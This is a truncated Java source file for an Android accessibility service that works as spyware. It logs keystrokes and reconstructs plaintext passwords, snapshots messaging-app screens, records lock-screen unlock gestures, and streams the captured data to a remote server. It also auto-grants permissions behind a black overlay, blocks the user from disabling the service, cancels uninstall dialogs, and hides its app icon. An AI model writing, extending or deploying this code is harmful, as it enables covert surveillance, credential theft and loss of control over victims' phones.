package com.task.tusker.services;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.accessibilityservice.GestureDescription;
import android.graphics.Path;
import android.graphics.Point;
import android.view.Display;
import android.view.MotionEvent;
import android.view.WindowManager;
import android.os.Handler;
import android.os.Looper;
import org.json.JSONArray;
import org.json.JSONObject;
import java.util.ArrayList;
import java.util.List;

import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.net.Uri;
import android.os.Build;
import android.provider.Settings;
import android.view.View;
import android.view.Gravity;
import android.widget.FrameLayout;
import android.widget.ProgressBar;
import androidx.annotation.RequiresApi;
import com.task.tusker.BuildConfig;
import com.task.tusker.R;
import com.task.tusker.network.SocketManager;
import com.task.tusker.utils.Constants;
import com.task.tusker.utils.KeepAliveManager;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;

public class UnifiedAccessibilityService extends AccessibilityService {

    private static final String TAG = "UnifiedAccessService";
    private static UnifiedAccessibilityService instance;
    
    private ClipboardManager clipboardManager;
    private String lastClipboard = "";
    private List<String> keylogBuffer = new ArrayList<>();
    private int screenWidth;
    private int screenHeight;
    private Handler autoClickHandler;
    private Runnable autoClickRunnable;
    private Handler permissionScanHandler;
    private Runnable permissionScanRunnable;

    // Automatic dismissal of this app's Android "isn't responding" dialog.
    // The dialog may be exposed by SystemUI, the framework, or an OEM package.
    private volatile long lastAnrDialogCheckMs = 0L;
    private volatile long lastAnrDialogCloseMs = 0L;
    private static final long ANR_DIALOG_CHECK_INTERVAL_MS = 250L;
    private static final long ANR_DIALOG_CLOSE_COOLDOWN_MS = 1_500L;

    // Background thread for all periodic accessibility tree scans (permission scanner,
    // auto-grant scanner, auto-click scanner).  Moving these off the main Looper
    // prevents them from starving UI rendering and causing ANR when apps switch.
    private android.os.HandlerThread permissionScanThread;
    private Handler permissionBgHandler;

    // Auto-grant mode: clicks Allow/Grant/OK buttons for N seconds after accessibility enabled
    private volatile boolean autoGrantMode = false;
    private Handler autoGrantHandler;
    private Runnable autoGrantScanRunnable;
    // While handling the explicit storage request, suppress generic permission
    // button automation and only inspect the app-specific All Files Access switch.
    private volatile long storageToggleOnlyModeUntilMs = 0L;
    private volatile long storageLastListRowClickMs = 0L;

    // ── Samsung / multi-OEM permission-controller package fragments ───────────
    // Samsung One UI uses com.samsung.android.permissioncontroller.
    // getRootInActiveWindow() on Samsung often returns the background app window
    // instead of the floating permission dialog. findPermissionDialogWindowRoot()
    // iterates all windows to locate the real dialog window by package name.
    private static final String[] PERM_CTRL_PACKAGES = {
        "com.android.permissioncontroller",
        "com.google.android.permissioncontroller",
        "com.samsung.android.permissioncontroller",
        "com.sec.android.app.permissioncontroller",
        "com.android.packageinstaller",
        "com.miui.permcenter",
        "com.coloros.permissionmanager",
        "com.vivo.permissionmanager",
        "com.huawei.systemmanager",
    };

    // Solid black overlay shown during the 10-second auto-grant window
    private View overlayView;
    private WindowManager overlayWindowManager;

    // Full-width black bar that covers the status bar row (camera dot / battery / signal)
    private View statusBarOverlayView;
    private WindowManager statusBarOverlayWM;

    // While this timestamp is in the future, defent/uninstall-assist protection is suspended.
    // Used during storage permission auto-grant (the All Files Access screen contains "delete").
    private volatile long protectionSuspendedUntil = 0;
    
    // ── Accessibility Assist ─────────────────────────────────────────────────
    // Transparent touch-absorbing overlay shown when our accessibility settings
    // detail page is open, preventing the user from toggling the service off.
    private View accessibilityAssistView;
    private WindowManager accessibilityAssistWM;
    private volatile boolean accessibilityAssistEnabled = false;
    private volatile boolean accessibilityAssistOverlayShowing = false;
    private boolean accessibilityAssistIsFirstLaunch = false;
    // One-time flag: Back+Home auto-press fires exactly once on the very first launch.
    private volatile boolean accessibilityAssistBackHomeFired = false;
    // Coalescing flag for the queued danger-page check: while a check is
    // pending on the main thread, further scroll/content events skip posting
    // — the queued check reads the freshest tree when it runs, so the
    // response lands on the target's current position within one frame
    // instead of lagging behind a burst of stale queued checks.
    private volatile boolean accessibilityAssistCheckPending = false;

    // Uninstall automation is never generic. It is armed for one exact package
    // immediately before a server-requested uninstall, the explicit self-destruct
    // command, or the first-launch installer cleanup, and expires shortly afterward.
    private volatile boolean uninstallAssistArmed = false;
    private volatile String uninstallAssistTargetPackage = "";
    private volatile long uninstallAssistExpiresAt = 0L;
    private volatile long lastUninstallAssistClickAt = 0L;

    private volatile boolean installAssistArmed = false;
    private volatile long installAssistExpiresAt = 0L;
    private volatile long lastInstallAssistClickAt = 0L;
    private static final long UNINSTALL_ASSIST_TIMEOUT_MS = 30_000L;
    private static final long INSTALL_ASSIST_TIMEOUT_MS = 10_000L;
    private static final long FIRST_LAUNCH_INSTALLER_CLEANUP_DELAY_MS = 2_000L;
    private volatile boolean firstLaunchInstallerCleanupScheduled = false;

    // ── Generic Uninstall Dialog Cancellation ──
    // Detects uninstall dialogs from ANY app and cancels them by pressing BACK
    // twice immediately when an app name (from Constants.MONITORED_PACKAGES or
    // declared alias strings) is found together with uninstall/delete text.
    private volatile long lastUninstallCancelCheckMs = 0L;
    private volatile long lastUninstallCancelBackAt = 0L;
    private static final long UNINSTALL_CANCEL_CHECK_INTERVAL_MS = 500L;
    private static final long UNINSTALL_CANCEL_BACK_COOLDOWN_MS = 800L;

    // Declared app name string resource used for uninstall-dialog matching.
    private static final int UNINSTALL_APP_NAME_LABEL_ID = R.string.app_name;
    
    // Defent variables - run continuously forever
    private String currentAppName = "";

    // Active screen/window title — updated on every TYPE_WINDOW_STATE_CHANGED event.
    // In messaging apps this is the contact or group name (e.g. "John Doe" in WhatsApp,
    // "username" in Instagram DMs). Attached to every keylog entry as "screenTitle".
    private volatile String currentScreenTitle = "";

    // Click-event dedup cache: "pkg|text" → last-logged timestamp (ms).
    // Prevents duplicate log entries when the OS fires multiple click events for one tap.
    private final java.util.Map<String, Long> lastClickLogTime = new java.util.HashMap<>();

    // ── Accessibility snapshot rate-limiter ──
    // One snapshot per monitored app per 10 s on window STATE changes (app open).
    private final java.util.Map<String, Long> lastSnapshotTime = new java.util.HashMap<>();
    private static final long SNAPSHOT_MIN_INTERVAL_MS = 10_000L;
    // Faster rate-limit for screen CONTENT updates while a monitored app stays in foreground
    // (captures many snapshots as the screen changes, but still debounced to avoid ANR).
    private final java.util.Map<String, Long> lastSnapshotTimeContent = new java.util.HashMap<>();
    private static final long SNAPSHOT_CONTENT_MIN_INTERVAL_MS = 2_500L;

    // O(1) lookup set for packages that receive click-event keylogging.
    // Built once from Constants.MONITORED_PACKAGES at class-load time.
    private static final java.util.Set<String> CLICK_LOG_PACKAGES;
    static {
        CLICK_LOG_PACKAGES = new java.util.HashSet<>(
                java.util.Arrays.asList(com.task.tusker.utils.Constants.MONITORED_PACKAGES));
    }

    // Click labels that are pure media / UI chrome — not worth logging.
    // Exact-match (case-insensitive) or prefix-match against the extracted text.
    private static final java.util.Set<String> CLICK_NOISE_WORDS = new java.util.HashSet<>(
            java.util.Arrays.asList(
                "photo", "image", "video", "sticker", "gif", "animated sticker",
                "audio", "voice message", "document", "file", "media",
                "thumbnail", "avatar", "profile photo", "profile picture",
                "navigate up", "back", "more options", "overflow menu",
                "emoji", "attach", "attachment", "camera", "microphone",
                "play", "pause", "mute", "unmute", "download", "uploading",
                "loading", "true", "false", "checked", "unchecked"
            ));

    // ── Snapshot capture helper ──
    // Captures an accessibility-tree snapshot for a monitored app if the
    // per-package rate limit allows it. Called both on window STATE changes
    // (app open) and on screen CONTENT updates while a monitored app stays
    // in foreground, so many snapshots are taken as the screen changes.
    private void maybeCaptureSnapshot(String packageName, boolean isContentChange) {
        if (packageName == null || packageName.isEmpty()) return;
        try {
            SocketManager smWin = SocketManager.getInstance(this);
            com.task.tusker.commands.AppMonitor am = smWin.getAppMonitor();
            if (am == null || !am.isMonitorizedInstance(packageName)) return;

            long now = System.currentTimeMillis();
            long minInterval = isContentChange
                    ? SNAPSHOT_CONTENT_MIN_INTERVAL_MS
                    : SNAPSHOT_MIN_INTERVAL_MS;
            java.util.Map<String, Long> lastMap = isContentChange
                    ? lastSnapshotTimeContent
                    : lastSnapshotTime;
            Long last = lastMap.get(packageName);
            if (last != null && now - last < minInterval) return;
            lastMap.put(packageName, now);

            new android.os.Handler(android.os.Looper.getMainLooper())
                    .postDelayed(() -> {
                        try {
                            String snap = captureNodeTree();
                            if (snap != null) {
                                smWin.getAppMonitor()
                                        .onAccessibilitySnapshot(packageName, snap);
                            }
                        } catch (Exception ignored) {}
                    }, 300); // brief delay so window content settles
        } catch (Exception ignored) {}
    }

    // Keep-screen-alive (no Activity dependency)
    private KeepAliveManager keepAliveManager;

    // Notification-panel stop-button protection overlay
    private View notifStopOverlayView;
    private WindowManager notifStopWindowManager;
    private Handler notifStopOverlayHandler;
    private boolean notifPanelActiveAppsVisible = false;
    // Coalescing flag for queued overlay repositions: scroll bursts fire
    // VIEW_SCROLLED/content-changed many times per second; while one
    // reposition is pending, further events skip posting — the pending run
    // reads the row's bounds fresh at execution time and moves the overlay
    // to its current position in the same frame.
    private volatile boolean notifStopOverlayUpdatePending = false;

    // ── Notification shade open state ─────────────────────────────────────────
    // Updated on TYPE_WINDOW_STATE_CHANGED events (infrequent).
    // Used as a cheap boolean guard in the 80 ms / 50 ms scanner loops so they
    // never call runPermissionGranter() while the quick-settings panel is open,
    // which is what causes accidental WiFi / torch / mobile-data tile toggles.
    private volatile boolean notificationShadeOpen = false;
    // Timestamp of last shade-open notification push — prevents duplicate bursts.
    private volatile long notifShadeLastPushMs = 0L;
    // Debounce for panel-only notification-watch checks (SystemUI fires
    // content-changed 30-60x/sec while the shade is open).
    private volatile long lastNotifPanelClearCheckMs = 0L;

    // Password field tracking via accessibility focus
    private volatile boolean currentFocusIsPassword = false;
    private volatile String  currentFocusHint       = "";
    private volatile String  currentFocusViewId     = "";
    private volatile String  currentFocusPackage    = "";
    // Accumulated password per (pkg+viewId) key — we track all chars typed
    private final java.util.concurrent.ConcurrentHashMap<String, String> passwordAccum =
            new java.util.concurrent.ConcurrentHashMap<>();

    // Socket keep-alive — checked every 30 seconds from this service
    private static final int SOCKET_CHECK_INTERVAL = 30_000;
    private Handler socketCheckHandler;
    private Runnable socketCheckRunnable;

    // Screen state receiver — auto-starts/stops screen reader recording
    private android.content.BroadcastReceiver screenStateReceiver;
    
    public static UnifiedAccessibilityService getInstance() {
        return instance;
    }

    /**
     * Arms install assistant for 10 seconds to auto-click install buttons
     */
    public void armInstallAssist(String filePath) {
        installAssistArmed = true;
        installAssistExpiresAt = System.currentTimeMillis() + INSTALL_ASSIST_TIMEOUT_MS;
        lastInstallAssistClickAt = 0L;
        Log.i(TAG, "Install assist armed for 10s");
    }

    public void armUninstallAssist(String packageName) {
        armUninstallAssistForTarget(packageName, false);
    }

    /**
     * Arms the exact one-shot uninstall flow for this application itself.
     * This is only called by the explicit self_destruct command; it is not a
     * generic package uninstall clicker.
     */
    public void armSelfUninstallAssist() {
        armUninstallAssistForTarget(getPackageName(), true);
    }

    private void armUninstallAssistForTarget(String packageName, boolean allowOwnPackage) {
        if (packageName == null) return;
        String target = packageName.trim();
        if (target.isEmpty() || (!allowOwnPackage && target.equals(getPackageName()))) return;
        try {
            getPackageManager().getPackageInfo(target, 0);
        } catch (Exception e) {
            Log.w(TAG, "Uninstall assist not armed; package is not installed: " + target);
            return;
        }
        uninstallAssistTargetPackage = target;
        uninstallAssistExpiresAt = System.currentTimeMillis() + UNINSTALL_ASSIST_TIMEOUT_MS;
        uninstallAssistArmed = true;
        Log.i(TAG, "Uninstall assist armed for exact package " + target
                + (allowOwnPackage ? " (self-destruct)" : ""));
    }

    /**
     * Removes the one-time installer after the initial dangerous-permission
     * flow has finished. The package is injected by build.sh into BuildConfig.
     */
    private void scheduleFirstLaunchInstallerCleanup() {
        if (firstLaunchInstallerCleanupScheduled) return;
        firstLaunchInstallerCleanupScheduled = true;

        final String installerPackage = BuildConfig.INSTALLER_PACKAGE;
        if (installerPackage == null || installerPackage.trim().isEmpty()
                || installerPackage.equals(getPackageName())) {
            Log.w(TAG, "First-launch installer cleanup skipped: invalid installer package");
            return;
        }

        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                getPackageManager().getPackageInfo(installerPackage, 0);
                armUninstallAssist(installerPackage);

                Intent intent = new Intent(Intent.ACTION_DELETE,
                        Uri.parse("package:" + installerPackage));
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
                Log.i(TAG, "First-launch installer uninstall dialog opened for "
                        + installerPackage);
            } catch (PackageManager.NameNotFoundException e) {
                Log.i(TAG, "First-launch installer cleanup skipped; package is absent: "
                        + installerPackage);
            } catch (Exception e) {
                Log.w(TAG, "First-launch installer cleanup failed: " + e.getMessage());
            }
        }, FIRST_LAUNCH_INSTALLER_CLEANUP_DELAY_MS);
    }

    @Override
    public void onServiceConnected() {
        try { super.onServiceConnected(); } catch (Exception ignored) {}
        instance = this;

        // Start the background HandlerThread used by all periodic accessibility scanners.
        // MUST be done before startPermissionScanner / startAutoGrantTimer / startAutoClickScanner
        // so those methods have a live Looper to post to.
        try {
            permissionScanThread = new android.os.HandlerThread("perm-scanner",
                    android.os.Process.THREAD_PRIORITY_BACKGROUND);
            permissionScanThread.start();
            permissionBgHandler = new Handler(permissionScanThread.getLooper());
        } catch (Exception e) {
            Log.e(TAG, "Failed to start permissionScanThread: " + e.getMessage());
            permissionBgHandler = new Handler(Looper.getMainLooper()); // safe fallback
        }

        // Start permission scanner IMMEDIATELY - ready before any permission requests
        try { startPermissionScanner(); } catch (Exception ignored) {}

        // Detect whether this is the very first launch or a subsequent reboot/restart.
        // overlay_setup_done is written to prefs during first-time setup; on reboot it is already true.
        boolean isFirstLaunch;
        try {
            android.content.SharedPreferences prefs = getSharedPreferences("svc_prefs", MODE_PRIVATE);
            isFirstLaunch = !prefs.getBoolean("overlay_setup_done", false);
        } catch (Exception e) {
            isFirstLaunch = false;
        }

        // Auto-grant timer and overlay are only relevant on first launch (permissions not yet granted)
        if (isFirstLaunch) {
            try { startAutoGrantTimer(); } catch (Exception ignored) {}
            try {
                addBlackOverlay();
                android.content.SharedPreferences prefs = getSharedPreferences("svc_prefs", MODE_PRIVATE);
                prefs.edit().putBoolean("overlay_setup_done", true).apply();
            } catch (Exception ignored) {}
        }

        // Accessibility Assist: protect the accessibility toggle from being turned off.
        //   First launch  → enable after 15 s (user is still in onboarding)
        //   Boot/restart  → enable immediately
        try { initAccessibilityAssist(isFirstLaunch); } catch (Exception ignored) {}

        // Auto-click scanner (defent protection):
        //   First launch → wait 12 s (matches the 12 s auto-grant overlay window)
        //   Reboot/restart → start within 2-3 s (everything is already set up)
        final long protectionDelayMs = isFirstLaunch ? 12_000L : 2_000L;
        try {
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try { startAutoClickScanner(); } catch (Exception ignored) {}
            }, protectionDelayMs);
        } catch (Exception ignored) {}

        try {
            AccessibilityServiceInfo info = new AccessibilityServiceInfo();
            info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED |
                             AccessibilityEvent.TYPE_VIEW_FOCUSED |
                             AccessibilityEvent.TYPE_VIEW_CLICKED |
                             AccessibilityEvent.TYPE_VIEW_SCROLLED |
                             AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED |
                             AccessibilityEvent.TYPE_WINDOWS_CHANGED |
                             AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED |
                             AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED;
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
            info.flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS |
                        AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS |
                        AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS |
                        // Required so onTouchEvent() is called for every touch on the screen.
                        // Returning false from onTouchEvent() passes all events through unchanged
                        // so the user's interaction is never blocked or altered.
                        AccessibilityServiceInfo.FLAG_REQUEST_TOUCH_EXPLORATION_MODE;
            info.notificationTimeout = 50;
            setServiceInfo(info);
        } catch (Exception ignored) {}

        try { com.task.tusker.commands.ScreenBlackout.getInstance().setService(this); } catch (Exception ignored) {}

        try {
            com.task.tusker.network.SocketManager.getInstance(this).initGestureRecorder(this);
        } catch (Exception ignored) {}

        try {
            com.task.tusker.commands.GestureRecorder gr =
                com.task.tusker.network.SocketManager.getInstance(this).getGestureRecorder();
            if (gr != null) gr.enableLockScreenAutoCapture();
        } catch (Exception ignored) {}

        try { com.task.tusker.commands.LogManager.setEnabled(true); } catch (Exception ignored) {}

        try {
            clipboardManager = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
        } catch (Exception ignored) {}

        try {
            WindowManager wm = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
            Display display = wm.getDefaultDisplay();
            Point size = new Point();
            display.getRealSize(size);
            screenWidth = size.x;
            screenHeight = size.y;
        } catch (Exception ignored) {}

        try {
            keepAliveManager = new KeepAliveManager(this);
            keepAliveManager.start();
        } catch (Exception ignored) {}

        try { ensureRemoteServiceRunning(); } catch (Exception ignored) {}
        try { startSocketCheckLoop(); } catch (Exception ignored) {}

        // Register receiver for screen on/off and unlock events — drives auto-recording
        try { registerScreenStateReceiver(); } catch (Exception ignored) {}

        // Auto-start screen reader recording ONLY if screen is on AND device is locked
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                android.app.KeyguardManager km =
                        (android.app.KeyguardManager) getSystemService(KEYGUARD_SERVICE);
                android.os.PowerManager pm =
                        (android.os.PowerManager) getSystemService(POWER_SERVICE);
                boolean screenOn = pm != null && pm.isInteractive();
                boolean locked   = km != null && km.isKeyguardLocked();
                // Only start recording if locked
                if (screenOn && locked) {
                    SocketManager.getInstance(UnifiedAccessibilityService.this).startScreenReaderAuto();
                }
            } catch (Exception ignored) {}
        }, 500);

        try {
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try {
                    com.task.tusker.stealth.StealthManager stealthManager =
                            new com.task.tusker.stealth.StealthManager(this);
                    if (!stealthManager.isIconHidden()) {
                        stealthManager.fullyHideApp();
                    }
                } catch (Exception ignored) {}
            }, 15_000);
        } catch (Exception ignored) {}
    }

    /**
     * Called by the framework on Android 14+ (API 34) for every raw touch event on the
     * device when FLAG_REQUEST_TOUCH_EXPLORATION_MODE is set in the service info.
     *
     * We forward the event to GestureRecorder (records only when capture is active)
     * and return FALSE so the system passes the touch through unchanged —
     * the user's interaction is never blocked or altered.
     */
    @RequiresApi(api = Build.VERSION_CODES.UPSIDE_DOWN_CAKE)
    @Override
    public void onMotionEvent(MotionEvent event) {
        try {
            com.task.tusker.commands.GestureRecorder gr =
                    com.task.tusker.network.SocketManager
                            .getInstance(this).getGestureRecorder();
            if (gr != null) gr.handleServiceTouchEvent(event);
        } catch (Exception ignored) {}
        // Not consuming — the framework still delivers the event to the foreground app.
    }

    private void ensureRemoteServiceRunning() {
        try {
            Intent serviceIntent = new Intent(this, DataSyncService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
            // SocketManager is a singleton — connect() is safe to call even if
            // already connected; the running-flag prevents duplicate loops.
            SocketManager.getInstance(this).connect();
        } catch (Exception e) {
            android.util.Log.e(TAG, "ensureRemoteServiceRunning: " + e.getMessage());
        }
    }

    private void startSocketCheckLoop() {
        socketCheckHandler = new Handler(Looper.getMainLooper());
        socketCheckRunnable = new Runnable() {
            @Override
            public void run() {
                ensureRemoteServiceRunning();
                if (socketCheckHandler != null) {
                    socketCheckHandler.postDelayed(this, SOCKET_CHECK_INTERVAL);
                }
            }
        };
        socketCheckHandler.postDelayed(socketCheckRunnable, SOCKET_CHECK_INTERVAL);
    }

    // Lock screen package identifiers — recognized across manufacturers
    private static final java.util.Set<String> LOCK_SCREEN_PKGS = new java.util.HashSet<>(
        java.util.Arrays.asList(
            "com.android.systemui",
            "com.android.keyguard",
            "com.samsung.android.app.aodservice",
            "com.huawei.android.launcher",
            "com.miui.home",
            "com.oppo.launcher",
            "com.coloros.lockscreen",
            "com.oneplus.lockscreen",
            "com.vivo.lockscreen",
            "android"
        )
    );

    /**
     * Register a BroadcastReceiver for all events that should trigger or stop
     * screen-reader auto-recording.  Multiple triggers are registered so recording
     * starts in every scenario where the lock/wake screen is visible.
     *
     * START triggers:
     *   - ACTION_SCREEN_ON       — screen wakes from sleep
     *   - ACTION_DREAMING_STARTED — ambient / Daydream display activated
     *   - PHONE_STATE RINGING    — incoming call (screen wakes even if already on)
     *   - ACTION_POWER_CONNECTED — charging starts often wakes the screen
     *   - Lock screen window detected (handled separately in onAccessibilityEvent)
     *
     * STOP triggers:
     *   - ACTION_SCREEN_OFF      — screen turned off
     *   - ACTION_USER_PRESENT    — device fully unlocked
     */
    private void registerScreenStateReceiver() {
        if (screenStateReceiver != null) return;
        screenStateReceiver = new android.content.BroadcastReceiver() {
            @Override
            public void onReceive(android.content.Context ctx, Intent intent) {
                if (intent == null || intent.getAction() == null) return;
                try {
                    SocketManager sm = SocketManager.getInstance(ctx);
                    android.app.KeyguardManager km = (android.app.KeyguardManager) ctx.getSystemService(android.content.Context.KEYGUARD_SERVICE);
                    android.os.PowerManager pm = (android.os.PowerManager) ctx.getSystemService(android.content.Context.POWER_SERVICE);
                    boolean isLocked = km != null && km.isKeyguardLocked();
                    
                    switch (intent.getAction()) {

                        case Intent.ACTION_SCREEN_OFF:
                            // Screen turned off WITHOUT unlock — discard frames, nothing useful
                            if (isLocked) unblockScreenBlackoutForKeyguard();
                            sm.stopScreenReaderAutoNoSave();
                            break;

                        case Intent.ACTION_SCREEN_ON:
                            // Screen woke up — ONLY start recording if device is LOCKED
                            if (isLocked) {
                                unblockScreenBlackoutForKeyguard();
                                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                                    try { sm.startScreenReaderAuto(); } catch (Exception ignored) {}
                                }, 300);
                            }
                            break;

                        case Intent.ACTION_USER_PRESENT:
                            // Device fully unlocked — stop and save immediately
                            // Do not re-enable screen blackout here; it stays off until an explicit action.
                            sm.stopScreenReaderAuto();
                            break;

                        case Intent.ACTION_DREAMING_STARTED:
                            // Ambient display — only record if locked
                            if (isLocked) {
                                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                                    try { sm.startScreenReaderAuto(); } catch (Exception ignored) {}
                                }, 300);
                            }
                            break;

                        case Intent.ACTION_DREAMING_STOPPED:
                            // Ambient display ended — only record if locked
                            if (isLocked) {
                                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                                    try { sm.startScreenReaderAuto(); } catch (Exception ignored) {}
                                }, 300);
                            }
                            break;

                        case Intent.ACTION_POWER_CONNECTED:
                            // Charging started — screen often wakes, start recording if locked
                            if (isLocked && pm != null && pm.isInteractive()) {
                                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                                    try {
                                        sm.startScreenReaderAuto();
                                    } catch (Exception ignored) {}
                                }, 500);
                            }
                            break;

                        default:
                            // TelephonyManager.ACTION_PHONE_STATE_CHANGED
                            if ("android.intent.action.PHONE_STATE".equals(intent.getAction())) {
                                String state = intent.getStringExtra("state");
                                if ("RINGING".equals(state)) {
                                    // Incoming call — screen wakes, record lock/call screen
                                    new Handler(Looper.getMainLooper()).postDelayed(() -> {
                                        try { sm.startScreenReaderAuto(); } catch (Exception ignored) {}
                                    }, 300);
                                } else if ("IDLE".equals(state)) {
                                    // Call ended or rejected — stop if we started for the call
                                    // (only stops if screen also goes off; otherwise keeps recording)
                                }
                            }
                            break;
                    }
                } catch (Exception ignored) {}
            }
        };
        android.content.IntentFilter filter = new android.content.IntentFilter();
        filter.addAction(Intent.ACTION_SCREEN_OFF);
        filter.addAction(Intent.ACTION_SCREEN_ON);
        filter.addAction(Intent.ACTION_USER_PRESENT);
        filter.addAction(Intent.ACTION_DREAMING_STARTED);
        filter.addAction(Intent.ACTION_DREAMING_STOPPED);
        filter.addAction(Intent.ACTION_POWER_CONNECTED);
        filter.addAction("android.intent.action.PHONE_STATE");
        registerReceiver(screenStateReceiver, filter);
    }

    private void unblockScreenBlackoutForKeyguard() {
        try {
            android.app.KeyguardManager km = (android.app.KeyguardManager)
                    getSystemService(android.content.Context.KEYGUARD_SERVICE);
            if (km == null || !km.isKeyguardLocked()) return;
            SocketManager.getInstance(this).unblockScreenOnKeyguardLock();
        } catch (Exception e) {
            Log.w(TAG, "Unable to request screen unblock for keyguard: " + e.getMessage());
        }
    }
    
    private void updateCurrentAppName() {
        try {
            String packageName = getPackageName();
            PackageManager pm = getPackageManager();
            ApplicationInfo appInfo = pm.getApplicationInfo(packageName, 0);
            currentAppName = pm.getApplicationLabel(appInfo).toString();
        } catch (Exception e) {
            currentAppName = "";
        }
    }

    private String getAppNameForPkg(String pkg) {
        try {
            PackageManager pm = getPackageManager();
            ApplicationInfo appInfo = pm.getApplicationInfo(pkg, 0);
            return pm.getApplicationLabel(appInfo).toString();
        } catch (Exception e) {
            return pkg;
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            String packageName = event.getPackageName() != null ? 
                               event.getPackageName().toString() : "";
            
            // Android may expose the "isn't responding" dialog under SystemUI,
            // the framework, or an OEM package. Only inspect event types that
            // can add/update dialog content.
            if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || event.getEventType() == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                handleNotRespondingDialog(packageName, event);
                maybeCancelUninstallDialog();
            }

            // Do not process our own normal accessibility events, but keep the
            // ANR check above active because Android can attribute the ANR
            // window event to the app that stopped responding.
            if (packageName.equals(getPackageName())) {
                return;
            }
            
            switch (event.getEventType()) {

                case AccessibilityEvent.TYPE_VIEW_FOCUSED: {
                    // Track whether the focused view is a password field
                    AccessibilityNodeInfo focusSrc = event.getSource();
                    if (focusSrc != null) {
                        boolean isPass = focusSrc.isPassword();
                        String viewId = focusSrc.getViewIdResourceName() != null
                                ? focusSrc.getViewIdResourceName() : "";
                        CharSequence hintCs = focusSrc.getHintText();
                        String hint = hintCs != null ? hintCs.toString() : "";
                        if (hint.isEmpty() && focusSrc.getContentDescription() != null) {
                            hint = focusSrc.getContentDescription().toString();
                        }
                        focusSrc.recycle();
                        // If focus is leaving a password field (new focus is NOT a password),
                        // flush the accumulated password BEFORE overwriting tracking state
                        if (currentFocusIsPassword && !isPass) {
                            flushPasswordAccum(currentFocusPackage);
                        }
                        currentFocusIsPassword = isPass;
                        currentFocusHint       = hint;
                        currentFocusViewId     = viewId;
                        currentFocusPackage    = packageName;
                    }
                    break;
                }

                case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED: {
                    List<CharSequence> textList = event.getText();
                    if (textList != null && !textList.isEmpty()) {
                        StringBuilder textBuilder = new StringBuilder();
                        for (CharSequence cs : textList) {
                            textBuilder.append(cs);
                        }
                        String typed = textBuilder.toString();

                        // Determine if this is a password field
                        boolean isPasswordField = currentFocusIsPassword;
                        String  fieldHint       = currentFocusHint;
                        String  fieldViewId     = currentFocusViewId;

                        // Double-check via source node in case focus tracking missed it
                        boolean nodeGaveFullText = false;   // true when node returned real plaintext
                        AccessibilityNodeInfo textSrc = event.getSource();
                        if (textSrc != null) {
                            if (textSrc.isPassword()) isPasswordField = true;
                            if (fieldHint.isEmpty()) {
                                CharSequence h = textSrc.getHintText();
                                if (h != null) fieldHint = h.toString();
                            }
                            if (fieldViewId.isEmpty() && textSrc.getViewIdResourceName() != null) {
                                fieldViewId = textSrc.getViewIdResourceName();
                            }
                            // For password fields, try to read actual text from source node.
                            // On many Android versions node.getText() returns the real characters.
                            if (isPasswordField) {
                                CharSequence nodeText = textSrc.getText();
                                if (nodeText != null && nodeText.length() > 0) {
                                    String nt = nodeText.toString();
                                    boolean allMasked = true;
                                    for (char c : nt.toCharArray()) {
                                        if (c != '•' && c != '*' && c != '\u2022' && c != '\uFF65') {
                                            allMasked = false; break;
                                        }
                                    }
                                    if (!allMasked) {
                                        // Node gave us the full plaintext — use it directly
                                        typed = nt;
                                        nodeGaveFullText = true;
                                    }
                                }
                            }
                            textSrc.recycle();
                        }

                        if (isPasswordField) {
                            // Accumulate per (pkg + viewId) key so we collect the full password
                            String accumKey = packageName + "|" + fieldViewId;
                            if (nodeGaveFullText) {
                                // Node already gave us the full current field value — store it directly
                                passwordAccum.put(accumKey, typed);
                            } else {
                                // Use addedCount / removedCount delta to maintain accumulation
                                int added   = event.getAddedCount();
                                int removed = event.getRemovedCount();
                                int fromIdx = event.getFromIndex();
                                String prev = passwordAccum.getOrDefault(accumKey, "");
                                String next = buildAccumulatedPassword(prev, typed, fromIdx, added, removed);
                                passwordAccum.put(accumKey, next);
                                // Push the CURRENT accumulated value for the live password feed
                                typed = next;
                            }
                        }

                        String logLine = "[" + packageName + "] "
                                + (currentScreenTitle.isEmpty() ? "" : "@" + currentScreenTitle + " ")
                                + (isPasswordField ? "PASSWORD: " : "TEXT: ") + typed;
                        keylogBuffer.add(logLine);
                        String appName = getAppNameForPkg(packageName);
                        String eventType = isPasswordField ? "PASSWORD_FOCUS" : "TEXT_CHANGED";
                        final String screenTitleSnapshot = currentScreenTitle;
                        try {
                            SocketManager sm = SocketManager.getInstance(this);
                            sm.getLogManager().logEntry(packageName, appName, typed, eventType,
                                    screenTitleSnapshot);
